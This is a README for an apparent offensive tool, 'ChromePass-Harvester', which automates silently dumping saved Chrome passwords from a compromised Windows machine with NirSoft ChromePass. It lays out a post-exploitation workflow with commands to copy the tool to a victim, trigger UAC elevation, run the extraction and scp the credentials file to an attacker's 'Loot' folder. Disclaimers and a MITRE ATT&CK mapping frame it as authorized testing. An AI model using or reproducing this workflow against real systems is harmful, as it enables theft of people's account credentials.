# 🕵️‍♂️ ChromePass-Harvester

**Automate Chrome credential extraction silently using ChromePass.exe — Offensive Security Research Tool**

---

## 📖 Description

This repository contains a **VBS automation script** that automates the harvesting of saved Google Chrome passwords from a Windows system using [ChromePass](https://www.nirsoft.net/utils/chromepass.html).

Designed for **post-exploitation scenarios** where access to a target system is already established, and rapid credential extraction is required:

- Runs **ChromePass silently** without any GUI interaction.
- Automatically **searches for ChromePass.exe** in the Downloads folder.
- Extracts **all saved Chrome passwords** across profiles.
- Saves output to a **TXT file** in an auto-created folder.
- Requests **admin privileges** via UAC for proper execution.
- Includes **full error handling** and user feedback at every step.

> ⚠ **Disclaimer:** Only use this script for **authorized penetration testing or educational labs**. Using it on unauthorized systems is illegal.  

---


## 🔑 Key Features

- 🌟 Dynamic path resolution — works on **any Windows machine**, no hardcoding needed.
- 🤫 Silent execution — **no GUI pop-ups** during credential extraction.
- 🔍 **Auto-locates** ChromePass.exe inside the Downloads folder.
- 📁 **Auto-creates** output folder `Downloads\ExtractedPasswords\`.
- 🔐 Requests **admin privileges** via UAC (runas) automatically.
- 🛡️ Full error handling — catches and reports failures at every stage.
- 📄 Saves output as a **plain text file** for easy review.

---

## 🛠️ Workflow (Post-Exploitation Scenario)

### 1️⃣ Gain Access to the Target

You already have **remote or physical access** to the target system:

```
victim> whoami
victim> hostname
```

---

### 2️⃣ Transfer ChromePass CLI to the Target

1. Download the **command-line version of ChromePass** from NirSoft:
   [Download CLI tools package](https://www.nirsoft.net/password_recovery_tools.html)

   > ⚠️ NirSoft's CLI package requires authentication:
   > - Username: `download`
   > - Password: `nirsoft123!`
   > - Extract the package using the same password: `nirsoft123!`

2. Transfer `ChromePass.exe` to the target using **SCP**:

```bash
attacker> scp D:\Tools\ChromePass.exe victim@192.168.1.100:C:\Users\victim\Downloads\
```

3. Verify on the victim machine:

```
victim> dir C:\Users\victim\Downloads\ChromePass.exe
```

---

### 3️⃣ Transfer the VBS Script to the Target

Copy `chrome_extract.vbs` from this repo to the victim machine:

```bash
attacker> scp chrome_extract.vbs victim@192.168.1.100:C:\Temp\
```

Or create it directly on the victim:

```
victim> notepad C:\Temp\chrome_extract.vbs
```

Paste the full script content and save.

---

### 4️⃣ Execute the VBS Script (Elevated Privileges)

Run the script from the victim shell:

```
victim> cscript C:\Temp\chrome_extract.vbs
```

**What happens:**
- Script searches `Downloads` for `ChromePass.exe`
- Creates `Downloads\ExtractedPasswords\` folder automatically
- Triggers a **UAC elevation prompt** (admin rights required)
- ChromePass runs **silently** in the background
- Output saved to `Downloads\ExtractedPasswords\ChromePasswords.txt`

---

### 5️⃣ Verify Harvested Passwords

```
victim> type C:\Users\victim\Downloads\ExtractedPasswords\ChromePasswords.txt
```

Expected output format:

```
Origin URL : https://example.com/login
Action URL : https://example.com/login
User Name  : victim@gmail.com
Password   : P@ssw0rd123
Created    : 01/01/2025 10:00:00 am
Strength   : Very Strong
```

---

### 6️⃣ (Optional) Exfiltrate the Output File

Transfer the credentials file back to the attacker machine:

```bash
attacker> scp victim@192.168.1.100:C:\Users\victim\Downloads\ExtractedPasswords\ChromePasswords.txt D:\Loot\
```
---

## 🗺️ MITRE ATT&CK Mapping

| Technique | ID | Tactic |
|-----------|----|--------|
| Credentials from Web Browsers | [T1555.003](https://attack.mitre.org/techniques/T1555/003/) | Credential Access |
| Abuse Elevation Control Mechanism | [T1548.002](https://attack.mitre.org/techniques/T1548/002/) | Privilege Escalation |
| Automated Collection | [T1119](https://attack.mitre.org/techniques/T1119/) | Collection |

---

## ⚖️ Disclaimer

> This tool is strictly for **authorized use only**:
>
> - Only run on systems you **own** or have **explicit written permission** to test.
> - Unauthorized use is **illegal** and may result in criminal charges.
> - By using this script, you assume **full responsibility** for its actions.
